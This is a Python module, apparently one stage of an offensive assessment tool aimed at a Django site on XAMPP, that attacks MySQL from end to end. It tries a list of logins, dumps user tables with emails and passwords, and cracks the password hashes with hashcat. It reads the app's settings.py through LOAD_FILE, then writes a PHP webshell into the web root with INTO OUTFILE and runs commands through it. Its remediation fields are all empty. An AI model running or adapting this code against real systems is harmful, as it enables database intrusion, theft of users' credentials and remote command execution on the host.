"""M19 — MySQL/MariaDB: credenciais, esquema, dump, cracking e RCE."""

import os
import re
import shutil
import time

from lib import common, config

META = {"id": "M19"}

HASH = re.compile(r"^(pbkdf2_|argon2|\$2[aby]\$|\$argon2|\$pbkdf2|\*[0-9A-F]{40})")
TEMPO = re.compile(r"^\d+\.\d+$")


def _s(v):
    return "" if v is None else str(v)


def _limpo(txt):
    return [l for l in _s(txt).splitlines() if l.strip() and not TEMPO.match(l.strip())]


def _mysql(ctx, user, pw, sql, extra=()):
    cmd = ["mysql", "-h", ctx.target, "-P", str(config.MYSQL_PORT), "-u", user]
    if pw:
        cmd.append(f"-p{pw}")
    cmd += ["--protocol=TCP", "--connect-timeout=10", "--skip-ssl",
            "-N", "-B", *extra, "-e", sql]
    try:
        rc, o, e = common.sh(cmd, timeout=40)
    except Exception as ex:
        return 99, str(ex)
    return rc, (_s(o) + _s(e)).strip()


def _primeira(txt):
    linhas = _limpo(txt)
    return linhas[0].strip() if linhas else ""


def run(ctx):
    out, f = [], []
    if not common.tcp_open(ctx.target, config.MYSQL_PORT):
        return common.resultado("3306 fechada", [common.achado(
            "info", "MySQL não exposto", "porta fechada a partir desta rede", "",
            explorar=[], corrigir="")])

    f.append(common.achado(
        "medio", "Serviço MySQL acessível na rede",
        f"TCP {ctx.target}:{config.MYSQL_PORT} aceita ligação",
        "Alvo de brute force; se autenticar, dá acesso a todas as tabelas.",
        explorar=[f"nc -zv {ctx.target} {config.MYSQL_PORT}",
                  f"nmap -p{config.MYSQL_PORT} --script mysql-enum,mysql-users {ctx.target}"],
        corrigir=""))

    creds = None
    for user, pw in config.DB_USERS:
        rc, txt = _mysql(ctx, user, pw, "SELECT 1;")
        out.append(f"[{user}:{pw or '(vazio)'}] rc={rc} {_primeira(txt)}")
        if rc == 0:
            creds = (user, pw)
            break
        if "1130" in txt:
            out.append("  -> host de origem não autorizado")
        elif "1045" in txt:
            out.append("  -> password recusada")

    if not creds:
        f.append(common.achado(
            "medio", "MySQL exposto mas recusado remotamente",
            "1045 (password) ou 1130 (host) em todas as tentativas",
            "A porta aberta permite brute force; com shell no host ou túnel SSH, "
            "o root sem password entrega a BD.",
            explorar=[f"nmap -p{config.MYSQL_PORT} --script mysql-brute "
                      f"--script-args userdb=users.txt,passdb=pass.txt {ctx.target}",
                      f"ssh -L 3306:127.0.0.1:3306 utilizador@{ctx.target}"],
            corrigir=""))
        return common.resultado("\n".join(out), f)

    user, pw = creds
    ctx.state["db"] = creds
    out.append(f"\n*** AUTENTICADO como {user} ***")
    f.append(common.achado(
        "crit", f"Autenticação directa no MySQL ({user})",
        "aceite sem password" if not pw else f"credencial {user} aceite",
        "Leitura e escrita de toda a BD. Permite dump, alteração de dados e, "
        "com FILE, escrita de webshell.",
        explorar=[f"mysql -h {ctx.target} -u {user} -D {config.DB_NAME} -e 'show tables;'"],
        corrigir=""))

    for nome, q in (("versão", "SELECT VERSION(), @@version_compile_os, @@datadir;"),
                    ("privilégios", "SHOW GRANTS FOR CURRENT_USER();"),
                    ("bases", "SHOW DATABASES;")):
        rc, txt = _mysql(ctx, user, pw, q)
        out.append(f"\n>>> {nome}\n{txt}")
        if nome == "privilégios" and "ALL PRIVILEGES ON *.*" in txt:
            f.append(common.achado(
                "crit", "root com GRANT ALL em *.*", txt.replace("\n", " ")[:200],
                "Privilégio total: CREATE USER, DROP de bases e FILE para "
                "leitura/escrita de ficheiros.",
                explorar=[f"mysql -h {ctx.target} -u {user} -e 'SHOW GRANTS;'"],
                corrigir=""))

    # secure_file_priv: NULL e '' significam SEM restrição
    rc, sfc_txt = _mysql(ctx, user, pw, "SELECT @@secure_file_priv;")
    sfc = _primeira(sfc_txt)
    livre = sfc in ("", "NULL")
    out.append(f"\n>>> secure_file_priv = {sfc!r} ({'SEM restrição' if livre else 'limitado'})")
    if livre:
        f.append(common.achado(
            "alto", "secure_file_priv sem restrição",
            f"valor {sfc!r} — qualquer directório é escrevível",
            "Habilita INTO OUTFILE para fora do datadir: webshell no document root.",
            explorar=[f"mysql -h {ctx.target} -u {user} -e 'SELECT @@secure_file_priv;'"],
            corrigir=""))
    else:
        out.append(f"  escrita confinada a {sfc}")

    tabelas = _limpo(_mysql(ctx, user, pw, f"SHOW TABLES FROM {config.DB_NAME};")[1])
    out.append(f"\n>>> tabelas ({len(tabelas)})\n" + "\n".join(tabelas))

    if "test" in _limpo(_mysql(ctx, user, pw, "SHOW DATABASES;")[1]):
        _mysql(ctx, user, pw,
               "CREATE TABLE IF NOT EXISTS test.nx_probe (id INT, marca VARCHAR(32));")
        _mysql(ctx, user, pw,
               "INSERT INTO test.nx_probe VALUES (1, 'nexus');")
        rc, cnt = _mysql(ctx, user, pw, "SELECT COUNT(*) FROM test.nx_probe;")
        out.append(f"\n>>> escrita (test.nx_probe) -> {_primeira(cnt)} linha(s)")
        if _primeira(cnt) == "1":
            f.append(common.achado(
                "alto", "Escrita confirmada na base de dados",
                "CREATE + INSERT em test.nx_probe -> 1 linha",
                "Confirma capacidade de alterar dados de produção: elo, resultados, torneios.",
                explorar=[f"mysql -h {ctx.target} -u {user} -D {config.DB_NAME} "
                          f"-e \"UPDATE utilizadores SET nickname='pwned' WHERE id=1;\"",
                          f"mysql -h {ctx.target} -u {user} -D {config.DB_NAME} "
                          f"-e \"INSERT INTO torneios (nome) VALUES ('pwned');\""],
                corrigir=""))
        _mysql(ctx, user, pw, "DROP TABLE test.nx_probe;")

    hashes = []
    for tab in tabelas:
        if not any(k in tab.lower() for k in ("utilizador", "user", "jogador", "membro")):
            continue
        nomes = [l.split("\t")[0] for l in
                 _limpo(_mysql(ctx, user, pw, f"SHOW COLUMNS FROM {config.DB_NAME}.{tab};")[1])]
        out.append(f"\n>>> colunas {tab}: {nomes}")

        pw_col = next((c for c in nomes
                       if c.lower() in ("password", "palavra_passe", "pass", "hash")), None)
        if not pw_col:
            continue

        uteis = [c for c in nomes if c.lower() in
                 ("id", "nickname", "email", "nome", "nome_real", "steam_id", "elo")]
        uteis.append(pw_col)
        rc, dados = _mysql(ctx, user, pw,
                           f"SELECT {','.join(uteis)} FROM {config.DB_NAME}.{tab} LIMIT 60;")
        out.append(f">>> dump {tab}\n{dados}")
        if rc != 0 or not dados:
            continue
        ctx.evidencia(f"M19_{tab}.txt", dados)

        linhas = [l.split("\t") for l in _limpo(dados)]
        pos = uteis.index(pw_col)
        nick_pos = uteis.index("nickname") if "nickname" in uteis else 0

        claras = [(l[nick_pos], l[pos]) for l in linhas
                  if len(l) > pos and l[pos] and not HASH.match(l[pos].strip())]
        cifradas = [(l[nick_pos], l[pos]) for l in linhas
                    if len(l) > pos and l[pos] and HASH.match(l[pos].strip())]

        if claras:
            f.append(common.achado(
                "crit", f"Passwords em TEXTO LIMPO em {tab}",
                f"{len(claras)} registos: " + ", ".join(f"{n}:{p}" for n, p in claras[:5]),
                "Contas imediatamente utilizáveis, sem cracking.",
                explorar=[f"mysql -h {ctx.target} -u {user} -D {config.DB_NAME} "
                          f"-e 'SELECT nickname,{pw_col} FROM {tab};'"],
                corrigir=""))
            ctx.state["creds"] = claras[0]

        if cifradas:
            tipo = ("pbkdf2_sha256 (Django)" if cifradas[0][1].startswith("pbkdf2_")
                    else cifradas[0][1][:6])
            f.append(common.achado(
                "medio", f"Passwords com hash em {tab}", f"{len(cifradas)} registos, formato {tipo}",
                "Exige cracking offline; o formato é o do Django e o custo é o das "
                "iterações (1.500.000 aqui).",
                explorar=["hashcat -m 10000 h.txt rockyou.txt -O -w 3"],
                corrigir=""))

            if shutil.which("hashcat"):
                pot = os.path.join(ctx.sess_dir, "evidencias", "M19.pot")
                arq = os.path.join(ctx.sess_dir, "evidencias", "M19_hashes.txt")
                with open(arq, "w", encoding="utf-8") as fh:
                    fh.write("\n".join(h for _, h in cifradas) + "\n")
                wl = os.path.join(os.path.dirname(os.path.dirname(
                    os.path.abspath(__file__))), "wordlists", "passwords.txt")
                common.sh(["hashcat", "-m", "10000", "-a", "0", arq, wl,
                           "--potfile-path", pot, "-O", "-w", "3", "--force",
                           "--quiet"], timeout=180)
                _, mostrados, _ = common.sh(
                    ["hashcat", "-m", "10000", arq, "--show", "--potfile-path", pot],
                    timeout=60)
                crack = [l.split(":") for l in _s(mostrados).splitlines() if ":" in l]
                out.append(f"\n>>> cracking: {len(crack)}/{len(cifradas)}")
                for h, p in crack:
                    nick = next((n for n, hh in cifradas if hh == h), "?")
                    out.append(f"  {nick} -> {p}")
                if crack:
                    nick = next((n for n, hh in cifradas if hh == crack[0][0]), "?")
                    ctx.state["creds"] = (nick, crack[0][1])
                    f.append(common.achado(
                        "crit", f"Hash quebrado: {nick}",
                        f"{len(crack)} de {len(cifradas)} passwords recuperadas por dicionário",
                        "A conta fica utilizável na app; a password pode valer noutros serviços.",
                        explorar=[f"curl -c j -s {ctx.base_url}/login/ >/dev/null",
                                  f"curl -b j -X POST {ctx.base_url}/login/ "
                                  f"-d 'csrfmiddlewaretoken=TOKEN&nickname={nick}&password={crack[0][1]}'"],
                        corrigir=""))

    # ---- escrita em disco e RCE
    base_http = f"http://{ctx.target}:{config.XAMPP_PORTS[0]}"
    _, docroot = "", ""
    rc, vh = _mysql(ctx, user, pw,
                    "SELECT LOAD_FILE('C:/xampp/apache/conf/extra/httpd-vhosts.conf');")
    m = re.search(r"DocumentRoot\s+\"?([A-Za-z]:[^\s\"]+)", vh or "")
    docroot = m.group(1).replace("\\", "/") if m else "C:/xampp/htdocs"
    out.append(f"\n>>> DocumentRoot detectado: {docroot}")

    for alvo_cfg in (f"{docroot}/nexus_arena/settings.py",
                     f"{docroot}/nexus_arena/nexus_arena/settings.py"):
        rc, txt = _mysql(ctx, user, pw, f"SELECT LOAD_FILE('{alvo_cfg}');")
        if rc == 0 and "DATABASES" in (txt or ""):
            ctx.evidencia("M19_settings.py", txt)
            out.append(f"LOAD_FILE {alvo_cfg} -> {len(txt)}B")
            f.append(common.achado(
                "alto", "settings.py legível por SQL (LOAD_FILE)", alvo_cfg,
                "SECRET_KEY, credenciais de BD e ALLOWED_HOSTS em claro.",
                explorar=[f"mysql -h {ctx.target} -u {user} -e \"SELECT LOAD_FILE('{alvo_cfg}');\""],
                corrigir=""))
            break

    marca = f"nx{int(time.time())}"
    rc, t = _mysql(ctx, user, pw, f"SELECT '{marca}' INTO OUTFILE '{docroot}/{marca}.txt';")
    out.append(f"INTO OUTFILE -> rc={rc} {_primeira(t)}")
    if rc == 0:
        r = common.http(f"{base_http}/{marca}.txt", host_header=None)
        if marca in r["body"]:
            f.append(common.achado(
                "crit", "Escrita arbitrária em disco via MySQL (INTO OUTFILE)",
                f"{docroot}/{marca}.txt criado e servido por HTTP",
                "A BD escreve no document root: caminho directo para webshell.",
                explorar=[f"mysql -h {ctx.target} -u {user} -e "
                          f"'SELECT '{marca}' INTO OUTFILE ''{docroot}/x.txt'';'"],
                corrigir=""))

            shell = "<?php system($_GET['c']); ?>"
            php = f"{docroot}/nx.php"
            rc2, t2 = _mysql(ctx, user, pw,
                             f"SELECT 0x{shell.encode().hex()} INTO OUTFILE '{php}';")
            out.append(f"nx.php -> rc={rc2} {_primeira(t2)}")
            if rc2 == 0:
                r = common.http(f"{base_http}/nx.php?c=echo+NXOK", host_header=None)
                corpo = " ".join(re.sub(r"<[^>]+>", " ", r["body"]).split())
                out.append(f"  resposta: {corpo[:200]}")
                if "NXOK" in r["body"]:
                    saida = common.http(f"{base_http}/nx.php?c=whoami",
                                        host_header=None)["body"].strip()
                    out.append(f"  whoami = {saida[:60]!r}")
                    f.append(common.achado(
                        "crit", "Execução remota de comandos (webshell activa)",
                        f"GET /nx.php?c=whoami -> {saida[:60]}",
                        "Controlo do SO com as permissões do Apache.",
                        explorar=[f"curl '{base_http}/nx.php?c=whoami'",
                                  f"curl '{base_http}/nx.php?c=type+{docroot}/nexus_arena/settings.py'"],
                        corrigir=""))
                else:
                    f.append(common.achado(
                        "alto", "Webshell escrita mas PHP não executa",
                        f"nx.php criado; resposta: {corpo[:160]}",
                        "Escrita confirmada, execução ainda não. Falta acertar a sintaxe "
                        "do payload ou o Apache não mapeia .php nesse directório.",
                        explorar=[f"curl '{base_http}/nx.php?c=whoami'",
                                  f"curl '{base_http}/{marca}.txt'"],
                        corrigir=""))
    return common.resultado("\n".join(out), f)